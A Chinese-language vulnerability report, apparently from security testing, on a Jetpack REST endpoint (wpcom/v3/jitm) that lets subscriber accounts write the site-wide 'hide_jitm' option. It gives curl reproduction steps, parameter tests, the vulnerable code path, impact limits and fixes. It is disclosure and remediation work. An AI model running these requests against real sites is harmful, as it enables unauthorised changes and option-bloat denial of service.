# Jetpack wpcom/v3/jitm：仅 read 能力即可写站点级选项 hide_jitm

> 定位：**访问控制验证（低危）**。可用于证明「订阅者能触发管理员语义的写操作」，但**不能**用于 wp-admin 接管、权限提升或页面 iframe 注入。

## 1. 前置条件

- WordPress + Jetpack（`jetpack-jitm`、`wpcom-rest-api-v3-endpoint-jitm` 存在），REST API 未禁用。
- `GET /wp-json/` 的 `namespaces` 中含 `wpcom/v3`。没有 = Jetpack 未装/被禁用，本条不成立。
- 一个**任意已登录账号**，最低权限 `subscriber` 即可（capabilities 实测仅 `read / level_0 / subscriber`）。不需要管理员能力、不需要任何插件授权。
- 需要两样东西：`wordpress_logged_in_*` Cookie + 有效的 `X-WP-Nonce`（wp_rest action）。
- 匿名不可用（同一请求 401）。

## 2. 复现步骤

```bash
T=https://TARGET

# 0) 确认命名空间存在（不要只盯 wp/v2）
curl -s "$T/wp-json/" | jq -r '.namespaces[]' | grep -i wpcom

# 1) 取 wp_rest nonce（带已登录账号 Cookie）
curl -s -b cj.txt "$T/wp-admin/admin-ajax.php?action=rest-nonce"
# → 200, 10 位十六进制，如 4f2e879a57

# 2) 阴性对照：匿名直打
curl -s -i -X POST "$T/wp-json/wpcom/v3/jitm" \
  -H 'Content-Type: application/json' \
  -d '{"id":"zz-test-jitm","feature_class":"zz-test"}'
# → HTTP 401
# {"code":"invalid_user_permission_jetpack_delete_jitm_message",
#  "message":"You do not have the correct user permissions to perform this action.",
#  "data":{"status":401}}

# 3) 阳性：订阅者 Cookie + nonce
curl -s -i -b cj.txt -X POST "$T/wp-json/wpcom/v3/jitm" \
  -H 'Content-Type: application/json' \
  -H 'X-WP-Nonce: <nonce>' \
  -d '{"id":"zz-test-jitm","feature_class":"zz-test"}'
# → HTTP 200, Content-Type: application/json
# body: true
```

判据只有一条：**带订阅者 Cookie + 正确 nonce 返回 200 且 body 为 `true`**，而同一 body 匿名返回 401。两者同时成立才算通过。

## 3. 参数面（实测）

| 输入 | 结果 |
|---|---|
| `{"id":"任意","feature_class":"任意"}` | 200 `true` |
| `feature_class[]=a`（数组） | 400 `rest_invalid_type` |
| `id[]=a`（数组） | 400 `rest_invalid_type` |
| `feature_class` 长 4096 字节 | 200 `true`（键长无上限） |
| `feature_class` 含 `a:1:{s:3:"foo";s:3:"bar";}|"quoted"|back\slash|%00nul` | 200 `true`，仅作为普通字符串键落库，**未发生反序列化** |
| 订阅者 `GET /wp-json/wpcom/v3/jitm?message_path=wp:jetpack/marketplace` | 200 `[]`（站点无 JITM 消息，连“通知被抑制”的现场效果都没有对象可观测） |

## 4. 源码链

```
class-wpcom-rest-api-v3-endpoint-jitm.php
  dismiss_item_permissions_check() → current_user_can('read')        # 漏洞根因
  dismiss_item() → JITM::dismiss($id, $feature_class)
      → Post_Connection_JITM::dismiss()
           ├─ tracking->record_user_event('jitm_dismiss_client', {...})   # $id 进统计
           └─ save_dismiss($feature_class)
                $hide_jitm[$feature_class] = ['last_dismissal'=>time(),
                                              'number'=> (原有 n)+1]
                Jetpack_Options::update_option('hide_jitm', $hide_jitm)
```

`$feature_class` 完全客户端可控，作为 PHP 数组键写入**站点级**选项 `hide_jitm`。

## 5. 实害上限与边界（重要，别重复投入）

已确认的实害只有两项，均为站点级、非账号级：

1. 站点级抑制 Jetpack JITM 管理通知（`hide_jitm[$feature_class]` 写 `last_dismissal` / `number`）；
2. 以任意键（4096 字节键实测被接受）无限增长 `jetpack_options` 中的 `hide_jitm` 数组，极端滥用会撑大 autoload 选项，属 DoS 性质。

源码审计确认**无进一步利用面**：`hide_jitm` 在整个 Jetpack 代码树只有两处消费——
`class-post-connection-jitm.php:352` 与 `class-pre-connection-jitm.php:149`，都是
`isset($hidden_jitms[$envelope->feature_class])` 的**通知展示过滤键**。不存在 `unserialize`、HTML 拼接输出、SQL 拼接、文件路径或命令调用，也没有 role/capability 写入。因此：

- 不返回任何服务端数据（不是“越权读取”）；
- 不改变任何账号能力（不是权限提升）；
- 不落文件、不写入任何会被模板/公告/小工具渲染的内容（**不能**支撑页面或隐藏 iframe 注入）。

证伪条件：若后续版本把 `hide_jitm` 的键/值回显进后台 HTML、参与反序列化或文件/命令调用，则上述“不可升级”结论需重测。

## 6. 常见失败原因

- 只带 Cookie 不带 `X-WP-Nonce` → 403 `rest_cookie_invalid_nonce`（不是“洞不存在”）。
- nonce 来自别的 action / 别的会话 / 已过期 → 同上 403；重新取 `action=rest-nonce`。
- `Content-Type` 不是 `application/json`（表单编码会被当成空参数）。
- 目标没装 Jetpack，或 `wpcom/v3` 命名空间被安全插件禁用 → `/wp-json` 里根本没有该命名空间。
- 前置 WAF/CDN 对 `/wp-json` 有挑战 → 先确认 `GET /wp-json/wp/v2/users/me` 在登录态下 200，再判断 401 是否真实。
- 别用 `feature_class[]` 形式（400 rest_invalid_type），必须传字符串。

## 7. 修复建议

1. `dismiss_item_permissions_check()` 改为 `current_user_can('manage_options')`（或至少 `edit_pages`）。
2. `feature_class` 加长度上限（如 ≤64）与 `[a-z0-9_-]` 白名单。
3. `hide_jitm` 改为按用户存储（user meta），或对键数量/总大小做上限，避免低权账号做站点级状态写入。